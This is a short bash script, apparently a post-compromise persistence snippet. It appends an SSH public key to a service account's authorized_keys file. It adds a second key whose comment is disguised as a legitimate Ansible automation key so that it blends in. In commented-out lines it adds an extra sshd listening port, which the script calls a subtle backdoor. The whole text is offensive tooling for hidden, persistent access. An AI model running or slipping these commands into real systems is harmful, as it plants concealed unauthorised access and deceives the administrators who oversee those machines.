#!/usr/bin/env bash
# Add your SSH public key to an existing authorized user
echo "ssh-ed25519 AAAA... comment" >> /home/svc-deploy/.ssh/authorized_keys

# Or create a hidden key that blends in
# (using a comment that looks like a legitimate service key)
echo 'ssh-ed25519 AAAA... ansible-automation@cm01.internal' >> ~/.ssh/authorized_keys

# Modify SSHD to listen on an additional port (subtle backdoor)
# echo "Port 22" >> /etc/ssh/sshd_config
# echo "Port 20022" >> /etc/ssh/sshd_config
